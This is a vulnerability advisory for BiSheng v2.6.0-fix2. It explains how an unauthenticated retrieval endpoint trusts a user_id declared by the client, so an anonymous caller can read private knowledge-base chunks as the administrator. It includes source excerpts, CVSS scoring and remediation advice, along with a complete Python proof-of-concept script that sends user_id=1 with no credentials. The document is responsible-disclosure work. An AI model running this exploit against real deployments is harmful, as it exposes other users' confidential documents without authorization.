# BiSheng v2.6.0-fix2 RAG retrieval ACL bypass via client-declared user identity (user_id) (CWE-639, CVSS 7.5)

## Summary

BiSheng v2.6.0-fix2 exposes POST /api/v2/filelib/retrieve without authentication, and that endpoint builds the acting identity from a caller-supplied user_id in the JSON body. The per-user read check does run, but it evaluates the client-declared identity, so an anonymous caller who sends user_id=1 is authorized as the initial administrator and receives the text of document chunks from knowledge bases that identity can read, including private ones; omitting user_id falls back to the same default operator, and a valid low-privilege token with user_id=1 also yields that scope. Reading chunks requires the target knowledge base to already contain parsed, embedded files, which needs an embedding model configured on the deployment.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified on v2.6.0-fix2, the latest 2.6.x GitHub Release, commit 09b9b4d8, released 2026-08-11; earlier 2.x versions were not dynamically tested)
Component: OpenAPI v2 filelib retrieval endpoint (bisheng/open_endpoints) and the knowledge-space chat service it calls
CWE: CWE-639 (primary), CWE-306

ROOT CAUSE

The v2 router is mounted with no authentication dependency, and the filelib sub-router adds none:

    src/backend/bisheng/api/router.py:94-96
      router_rpc = APIRouter(prefix='/api/v2', )
      router_rpc.include_router(knowledge_router_rpc)
      router_rpc.include_router(filelib_router_rpc)

    src/backend/bisheng/open_endpoints/api/endpoints/filelib.py:53
      router = APIRouter(prefix='/filelib', tags=['OpenAPI', 'Knowledge'])

The retrieve endpoint takes the acting identity from the request body:

    src/backend/bisheng/open_endpoints/api/endpoints/filelib.py:620-637
      @router.post('/retrieve')
      async def retrieve_chunks(
              request: Request,
              req: RetrieveReq,
              version_repo: KnowledgeDocumentVersionRepository = Depends(get_knowledge_document_version_repository),
      ):
          ...
          login_user = await resolve_operator(req.user_id)

user_id is an ordinary optional integer field of the request schema, not a credential:

    src/backend/bisheng/open_endpoints/domain/schemas/filelib.py:44-49
      user_id: Optional[int] = Field(
          default=None,
          description="F030: act-on-behalf-of user id. When set, retrieval is scoped "
                      "to this user's visible resources/files; omit to run as the "
                      "configured default operator.",
      )

resolve_operator loads that user's row and constructs a full UserPayload for it, with no check that the caller is that user or is entitled to act for that user:

    src/backend/bisheng/open_endpoints/domain/utils.py:90-104
      if user_id is None:
          return await get_default_operator_async()

      target_user = await UserDao.aget_user(user_id)
      if not target_user:
          raise NotFoundError.http_exception()
      active = await UserTenantDao.aget_active_user_tenant(target_user.user_id)
      tenant_id = active.tenant_id if active else DEFAULT_TENANT_ID
      login_user = await UserPayload.init_login_user(
          user_id=target_user.user_id,
          user_name=target_user.user_name,
          tenant_id=tenant_id,
      )
      set_current_tenant_id(tenant_id)
      return login_user

The per-user read check is real, and it is evaluated against that constructed identity:

    src/backend/bisheng/knowledge/domain/services/knowledge_space_chat_service.py:979-983
      await KnowledgeService.permission_service.ensure_knowledge_read_async(
          login_user=self.login_user,
          owner_user_id=kb.user_id,
          knowledge_id=kb_id,
      )

So the authorization decision is correct for the identity that was declared, and the defect is that the declaration is unauthenticated and unchecked. The chunk text is then returned directly:

    src/backend/bisheng/open_endpoints/api/endpoints/filelib.py:659-670
      chunks = [
          RetrieveChunk(
              content=doc.page_content,
              ...

The shipped configuration makes the declared identity valuable: default_operator.user is 1 with enable_guest_access true (src/backend/bisheng/initdb_config.yaml:35-38), and user 1 is the initial administrator (the first registrant is forced to user_id=1 with the admin role; src/backend/bisheng/user/domain/services/user.py:274-287). Only three backend locations read enable_guest_access (flow.py:21, assistant.py:267, assistant.py:287); the filelib retrieve route is not one of them.

RELATED RETRIEVAL PATHS (static review only, not dynamically exercised in this report)

The same defect class appears in two further retrieval paths. The linsight workbench stores the knowledge-base ids submitted by the client unchanged and resolves them with an id-only query, and that list is reused as the SearchKnowledgeBase allow-list:

    src/backend/bisheng/linsight/domain/services/workbench_impl.py:266-267
      organization_knowledge_ids=submit_obj.organization_knowledge_ids,
      knowledge_space_ids=submit_obj.knowledge_space_ids,

    src/backend/bisheng/linsight/domain/task_exec.py:1163-1169
      org_ids = [int(x) for x in (session_model.organization_knowledge_ids or [])]
      space_ids = [int(x) for x in (session_model.knowledge_space_ids or [])]
      ids = org_ids + space_ids
      if not ids:
          return []
      try:
          return list(await KnowledgeDao.aget_list_by_ids(ids))

    src/backend/bisheng/knowledge/domain/models/knowledge.py:252-255
      async def aget_list_by_ids(cls, ids: list[int]) -> list[Knowledge]:
          async with get_async_db_session() as session:
              result = await session.exec(select(Knowledge).where(col(Knowledge.id).in_(ids)))
              return result.all()

The tool itself then fetches the knowledge base by primary key with no permission check (src/backend/bisheng/tool/domain/langchain/linsight_knowledge.py:97-111). In the workflow engine the RAG node's user_auth option defaults to false, and the value is passed through as check_auth:

    src/backend/bisheng/workflow/common/knowledge.py:199
      self._knowledge_auth = self.node_params.get("user_auth", False)

    src/backend/bisheng/workflow/common/knowledge.py:377-384
      self._knowledge_vector_list = KnowledgeRag.get_multi_knowledge_vectorstore_sync(
          invoke_user_id=self.user_id,
          knowledge_ids=self._knowledge_value,
          user_name=self.user_info.user_name,
          check_auth=self._knowledge_auth,
          ...

These two paths were confirmed by source review only. The dynamically verified path in this report is the anonymous v2 retrieve endpoint.

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "The v2 plane is an internal integration surface." The shipped compose publishes the backend on 7860 (docker/docker-compose.yml:85-86) and the frontend on 3001 (:160-161), and the nginx configuration proxies /api to backend:7860. The compose file configures no network allowlist, API key, or request signature on the v2 router; an operator-side firewall is outside the compose file and cannot be assumed. A comment describing external integration as the intended use is not a security control.
- "The per-user ACL makes this safe." The check exists and is enforced: in the same request, the real low-privilege test account's own id returned a business 403 "No permission to operate" with zero chunks, while user_id=1 returned the chunk. That is exactly the problem: the decision is correct for a client-chosen identity, and nothing authenticates the choice.
- "user_id is only a filter." It is not a filter over the caller's own data. It replaces the acting principal: resolve_operator constructs a UserPayload for the target user, seeds the tenant context from that user's active tenant, and the downstream permission service evaluates that user's relationship to the knowledge base. Declaring a different id changes what ensure_knowledge_read_async permits.
- "The default operator is a restricted service account." It is user 1, the initial administrator. The first registered user is forced to user_id=1 with the admin role, and the deployment's authorization tuples give user 1 the global super_admin relation. Omitting user_id altogether therefore also retrieves as that administrator rather than failing closed.
- "A target knowledge-base id is a secret." Knowledge-base ids are small sequential integers and are not treated as confidential; the same unauthenticated v2 surface lists and enumerates them. Even without enumeration, omitting user_id falls back to the administrator identity, so no low-privilege baseline exists that the caller must first exceed.
- "Marking the knowledge base private protects it." With auth_type set to PRIVATE, the declared owner request still returned the chunk. The retrieval check accepts the owner relation that the client declared, and PRIVATE changes who the owner is, not whether the declaration is verified.
- "A query that does not match the content cannot retrieve it." Retrieval returns the nearest indexed chunks with no similarity threshold, so an unrelated query still returned the chunk. That is vector-search behaviour and is not an authorization signal either way.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng deployment of v2.6.0-fix2; the shipped compose publishes the backend on 7860. The shipped default image tag is v2.6.0-fix, so pin or override it to dataelement/bisheng-backend:v2.6.0-fix2 before reproducing.
  - The deployment is initialized and user 1 (the initial administrator) exists.
  - A target knowledge base exists that user 1 can read, and it already contains at least one file that was parsed and embedded (knowledgefile.status = 2). Creating and embedding that file requires a registered embedding model on the deployment; this is an environment precondition for having retrievable chunks, not an authentication control.
  - You know that knowledge base's integer id. It is not a secret: ids are sequential, and the same unauthenticated v2 surface lists them.
  - No account, cookie, or Authorization header is used.
  - Read-only: this script retrieves chunks and prints metadata; it does not create, modify, or delete anything.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_KB_ID=<knowledge base id readable by user 1>
    export BISHENG_VICTIM_USER_ID=1
    (Windows: set the same names with set in cmd, or $env:BISHENG_BASE="..." in PowerShell. BISHENG_BASE defaults to http://127.0.0.1:7860 if omitted; BISHENG_KB_ID is required.)

Save the following as poc_bisheng_retrieve_identity.py, then run:
    python3 poc_bisheng_retrieve_identity.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 RAG retrieval ACL bypass via client-declared user identity (user_id) (CWE-639, CVSS 7.5)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import json
import os
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
RAW_KB = os.environ.get("BISHENG_KB_ID", "")
VICTIM_USER_ID = int(os.environ.get("BISHENG_VICTIM_USER_ID", "1"))
QUERY = "BISHENG_MARKER_"
URL = BASE + "/api/v2/filelib/retrieve"

def request(payload):
    body = json.dumps(payload).encode()
    req = urllib.request.Request(URL, data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as error:
        return error.code, error.read()
    except urllib.error.URLError as error:
        return -1, repr(error).encode()

def report(label, status, raw):
    try:
        body = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        print("[*] %s: HTTP %s (non-JSON body)" % (label, status))
        return None, 0
    if not isinstance(body, dict):
        print("[*] %s: HTTP %s (unexpected body)" % (label, status))
        return None, 0
    code = body.get("status_code")
    chunks = (body.get("data") or {}).get("chunks") or []
    print("[*] %s: HTTP %s business_code %s chunks %d"
          % (label, status, code, len(chunks)))
    for chunk in chunks[:5]:
        print("    knowledge_id=%s document_name=%s chunk_index=%s content_length=%d"
              % (chunk.get("knowledge_id"), chunk.get("document_name"),
                 chunk.get("chunk_index"), len(chunk.get("content") or "")))
    return code, len(chunks)

def main():
    if not RAW_KB.isdigit():
        print("[!] set BISHENG_KB_ID to a knowledge base id readable by the victim identity")
        return 2
    kb_id = int(RAW_KB)

    base_payload = {
        "query": QUERY,
        "knowledge_base_ids": [kb_id],
        "user_id": VICTIM_USER_ID,
        "top_k": 5,
    }
    status, raw = request(base_payload)
    code, count = report("A declared victim identity", status, raw)

    no_id_payload = {"query": QUERY, "knowledge_base_ids": [kb_id], "top_k": 5}
    status, raw = request(no_id_payload)
    report("B no user_id (default operator fallback)", status, raw)

    missing_user = dict(base_payload, user_id=999)
    status, raw = request(missing_user)
    report("C nonexistent user id", status, raw)

    missing_kb = dict(base_payload, knowledge_base_ids=[999999])
    status, raw = request(missing_kb)
    report("D nonexistent knowledge base id", status, raw)

    if code == 200 and count > 0:
        print("[+] chunk content was returned to an unauthenticated request that declared "
              "user_id=%d" % VICTIM_USER_ID)
        return 0
    print("[-] no chunk returned; verify the knowledge base id and that it has a parsed, "
          "embedded file")
    return 1

if __name__ == "__main__":
    sys.exit(main())
```

Expected result (measured on v2.6.0-fix2 on 2026-11-21):
  - A returns HTTP 200 with business status_code 200 and 1 chunk. The chunk carried knowledge_id 45, document_name victim_rag_<tag>.txt, chunk_index 0, and non-empty content whose text matched the marker file that had been ingested into that knowledge base. No Cookie or Authorization header was sent.
  - B (user_id omitted) also returns HTTP 200 with 1 chunk: the request falls back to the configured default operator, which is user 1.
  - C (user_id 999) returns business status_code 404 "This resource does not exist".
  - D (knowledge_base_ids [999999]) returns business status_code 404 "Knowledge resource 999999 not found". The platform wraps business errors in an HTTP 200 envelope, so assert on the body's status_code, not on the HTTP status.
  - The control that shows the ACL is real: the identical request declaring the real low-privilege test account (user_id 33, role 2) returned business status_code 403 "No permission to operate" with 0 chunks, while declaring user_id=1 returned the chunk. After the knowledge base's auth_type was updated to PRIVATE, the declared owner request still returned the chunk.
  - An independent adversarial rerun on the same day repeated the result with a fresh knowledge base (id 46) and fresh users (34 and 35), and also showed that a request carrying a valid low-privilege token in a cookie plus body user_id=1 returns 200, and that the same token with no user_id falls back to the default operator and also returns 200.

Cleanup: Nothing to clean up. The script performs only read requests and creates no rows, objects, or files.

## Impact

Vulnerability class: authorization bypass through a user-controlled key (CWE-639) on an endpoint that also lacks authentication for a critical function (CWE-306).

Who is affected: deployments that expose the /api/v2 filelib router on a reachable port (the shipped compose publishes 7860) and use the shipped default_operator configuration (user 1, the initial administrator; src/backend/bisheng/initdb_config.yaml:35-38). Because the retrieve route never reads the enable_guest_access setting, the exposure does not depend on an operator enabling guest access.

Attacker capabilities:
  - With no account, send user_id=1 and read the text of document chunks from any knowledge base that user 1 can read, together with document names, document ids, and chunk indexes.
  - Read knowledge bases marked PRIVATE when declaring the owner identity.
  - Omit user_id and obtain the same result through the default-operator fallback.
  - With an ordinary low-privilege account and token, put user_id=1 in the request body and obtain the administrator's retrieval scope, escalating beyond what the token permits.
  - Feed the retrieved third-party text into an attacker-controlled agent or workflow, where it can act as untrusted content in that agent's context.

CVSS 3.1: 7.5 (High) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
  AV:N  the v2 router is reachable over the network (shipped compose 7860:7860 at docker/docker-compose.yml:85-86; frontend 3001 at :160-161)
  AC:L  one JSON field; no race, no special condition, no victim interaction
  PR:N  no credentials are required; invalid or absent tokens are not rejected
  UI:N  no other user action is required
  S:U   the API and the tenant data are in the same deployment security scope
  C:H   chunk text, document names, and document ids from another user's knowledge base
  I:N   retrieval is read-only
  A:N   the request does not affect service availability

Alternative scoring:
  - If the maintainer treats the v2 surface as authenticated and requires a low-privilege account as the baseline, PR:L gives CVSS 3.1 6.5 (Medium) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N); anonymous access was demonstrated, so
    PR:N is the primary.
  - If the v2 API is treated as a separate security scope from the tenant data, S:C gives CVSS 3.1 8.6 (High) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N).
  - If a target knowledge-base or user id is treated as a secret that must be guessed,
    AC:H gives CVSS 3.1 5.9 (Medium)
    (CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N); ids are small sequential integers and
    the same unauthenticated surface lists them, so AC:L is the primary.
  - There is no integrity or availability impact; the two additional retrieval paths noted in DETAILS were not dynamically exercised and do not raise the score.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| **Score** | `7.5` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.00)(1-0.00) = 0.560000; Impact (S:U) = 6.42 x 0.560000 = 3.595200; Exploitability = 8.22 x 0.85 x 0.77 x 0.85 x 0.85 = 3.887043; Base = roundup(3.595200 + 3.887043) = 7.5.

## Remediation

1. Require authentication on the v2 router and its filelib sub-router, and derive the acting principal from the authenticated credential only.
2. Remove user_id from the retrieve request body, or reject any value that differs from the authenticated caller's id. Do not build a UserPayload from an unauthenticated identifier.
3. If an on-behalf-of protocol is genuinely required for integrations, issue a server-signed, short-lived ticket that names the target user, and verify that the caller is entitled to act for that user before resolving the identity.
4. Derive the tenant context from the authenticated principal, not from the declared user.
5. Apply the same rule to the linsight workbench knowledge selection and to the workflow RAG node's user_auth option, so that stored ids and node parameters are always intersected with what the acting user may read.
6. Record the real caller, separately from any declared identity, in the audit log.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-639 | Authorization Bypass Through User-Controlled Key | Primary weakness: the root cause described in Details. |
| 2 | CWE-306 | Missing Authentication for Critical Function | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-21 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-25 | Reported privately to the vendor (GitHub Security Advisory GHSA-pj9c-46qq-34m7) |
| 2026-12-10 | This advisory published (vendor's 10-business-day response window expired 2026-12-09 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2952](https://github.com/dataelement/bisheng/issues/2952)) |
| 2026-12-19 | Requested a CVE ID via the MITRE CNA-LR portal (pending assignment) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
